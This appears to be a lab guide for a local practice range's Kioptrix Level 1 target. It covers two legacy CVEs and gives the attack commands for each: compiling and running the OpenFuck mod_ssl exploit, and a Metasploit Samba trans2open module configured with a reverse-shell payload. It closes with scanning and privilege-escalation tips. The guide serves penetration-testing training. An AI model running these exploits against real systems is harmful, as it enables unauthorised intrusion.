| | |
|---|---|
| **ID** | 6 |
| **HTTP** | `http://127.0.0.1:8082` |
| **SMB** | `smbclient -L //127.0.0.1 -p 4445 -N` |
| **Container name** | `octorig-kioptrix` |

---

## Start / Stop

```bash
./octorig.sh start 6
./octorig.sh stop 6
```

---

## What It Covers

The classic VulnHub beginner boot2root. Attack paths mirror real-world late-90s / early-2000s vulnerabilities still present in legacy environments. The goal is to gain root.

| CVE | Service | Description |
|-----|---------|-------------|
| CVE-2002-0082 | Apache mod_ssl / OpenSSL | Buffer overflow — OpenFuck exploit |
| CVE-2003-0201 | Samba | trans2open buffer overflow |

---

## Attack Path 1 — mod_ssl (OpenFuck)

```bash
# Identify Apache version
curl -I http://127.0.0.1:8082

# Compile OpenFuck (requires libssl-dev)
gcc -o OpenFuck OpenFuck.c -lcrypto

# Run against Apache 1.3.20 on Linux x86
./OpenFuck 0x6b 127.0.0.1 443 -c 40
```

> The exact offset depends on the Apache/OpenSSL version. Use `./OpenFuck` with no args for the full target list.

---

## Attack Path 2 — Samba trans2open

```bash
# Enumerate SMB
smbclient -L //127.0.0.1 -p 4445 -N
enum4linux -a 127.0.0.1

# Metasploit
use exploit/linux/samba/trans2open
set RHOSTS 127.0.0.1
set RPORT 4445
set PAYLOAD linux/x86/shell_reverse_tcp
set LHOST 127.0.0.1
run
```

---

## Fallback Note

If the community Docker image is unavailable, the lab script falls back to a Samba container that exposes the same SMB attack surface. For full fidelity (including the Apache/mod_ssl attack), import the original OVA into VirtualBox from [VulnHub](https://www.vulnhub.com/entry/kioptrix-level-1,22/).

---

## Tips

- Run a full port scan first to map the attack surface:
  ```bash
  nmap -sV -p- 127.0.0.1 -Pn
  ```
- The SMB path is more reliable in the Docker environment than the mod_ssl path
- After getting a shell, check `/etc/passwd` and SUID binaries for privilege escalation
